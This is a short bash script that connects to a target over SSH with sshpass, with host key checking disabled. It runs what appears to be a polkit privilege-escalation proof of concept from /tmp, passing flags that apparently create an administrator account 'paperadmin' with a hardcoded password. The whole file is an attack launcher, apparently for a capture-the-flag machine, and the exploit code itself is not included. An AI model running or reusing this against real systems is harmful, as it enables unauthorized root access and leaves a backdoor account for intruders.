#!/usr/bin/env bash
set -euo pipefail
sshpass -p "$PASSWORD" ssh -o StrictHostKeyChecking=no "$USER@$TARGET_IP" 'bash /tmp/paper-polkit-poc.sh -u=paperadmin -p=PaperAdmin!23 -f=y'
